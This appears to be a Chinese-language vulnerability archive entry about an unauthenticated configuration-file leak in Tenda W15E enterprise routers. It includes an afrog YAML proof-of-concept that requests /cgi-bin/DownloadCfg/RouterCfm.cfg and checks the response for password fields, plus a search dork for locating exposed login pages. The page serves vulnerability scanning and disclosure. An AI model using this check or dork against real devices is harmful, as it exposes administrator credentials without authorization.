---
title: 'tenda-w15e-routercfm-cfg-config-leak: Tenda W15E企业级路由器 RouterCfm.cfg 配置文件泄漏漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Tenda W15E企业级路由器
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tenda-w15e-routercfm-cfg-config-leak.yaml
biupoc_url: https://poc.biu.life/ti/UqiCYVdTMNgbUVl2TFdTUt9ZOT-tyYoN2ifaWn2tgALkNtUK8mUeFfxHrXgAyhuDo_72AQ6Ue6aaY8UBDO_7YOYgI-qX6HGDmUvgNDyhnISI9NtG0rKOpHTKgXV1A_WpKd6bcSmXWzAvFpYsPbD_25TQ-6-ZplQaa5EMEA
references:
- https://blog.csdn.net/weixin_68647219/article/details/132021616
- https://www.hackjie.com/docs/3258.html
- https://www.saury.net/1657.html
- https://avd.aliyun.com/detail?id=AVD-2026-30140
- https://cn-sec.com/archives/1408314.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/README.md
- https://www.sentinelone.com/vulnerability-database/cve-2026-30140/
- https://vuldb.com/vuln/349853
- https://boschko.ca/tenda_ac1200_router/
---

# tenda-w15e-routercfm-cfg-config-leak: Tenda W15E企业级路由器 RouterCfm.cfg 配置文件泄漏漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/UqiCYVdTMNgbUVl2TFdTUt9ZOT-tyYoN2ifaWn2tgALkNtUK8mUeFfxHrXgAyhuDo_72AQ6Ue6aaY8UBDO_7YOYgI-qX6HGDmUvgNDyhnISI9NtG0rKOpHTKgXV1A_WpKd6bcSmXWzAvFpYsPbD_25TQ-6-ZplQaa5EMEA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Tenda W15E企业级路由器
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Tenda 企业级路由器 RouterCfm.cfg 配置文件可在未授权的情况下被读取，导致账号密码等敏感信息泄漏title=="Tenda | Login" && country="CN"

## PoC

```yaml
id: tenda-w15e-routercfm-cfg-config-leak

info:
  name: Tenda W15E企业级路由器 RouterCfm.cfg 配置文件泄漏漏洞
  author: zan8in
  severity: high
  description: |
    Tenda 企业级路由器 RouterCfm.cfg 配置文件可在未授权的情况下被读取，导致账号密码等敏感信息泄漏
    title=="Tenda | Login" && country="CN"
  reference:
    - http://wiki.peiqi.tech/wiki/iot/Tenda/Tenda%20W15E%E4%BC%81%E4%B8%9A%E7%BA%A7%E8%B7%AF%E7%94%B1%E5%99%A8%20RouterCfm.cfg%20%E9%85%8D%E7%BD%AE%E6%96%87%E4%BB%B6%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.html

rules:
  r0:
    request:
      method: GET
      path: /cgi-bin/DownloadCfg/RouterCfm.cfg
    expression: response.status == 200 && response.body.bcontains(b'sys.userpass=') && response.body.bcontains(b'sys.userpass.decode.pwd=')
expression: r0()
```

独立文件：[`pocs/2025/2025_tenda-w15e-routercfm-cfg-config-leak-tenda-w15e企业级路由器-routercfm-cfg-配置文件泄漏漏洞.yaml`](../../pocs/2025/2025_tenda-w15e-routercfm-cfg-config-leak-tenda-w15e企业级路由器-routercfm-cfg-配置文件泄漏漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tenda-w15e-routercfm-cfg-config-leak.yaml
- https://blog.csdn.net/weixin_68647219/article/details/132021616
- https://www.hackjie.com/docs/3258.html
- https://www.saury.net/1657.html
- https://avd.aliyun.com/detail?id=AVD-2026-30140
- https://cn-sec.com/archives/1408314.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/README.md
- https://www.sentinelone.com/vulnerability-database/cve-2026-30140/
- https://vuldb.com/vuln/349853
- https://boschko.ca/tenda_ac1200_router/
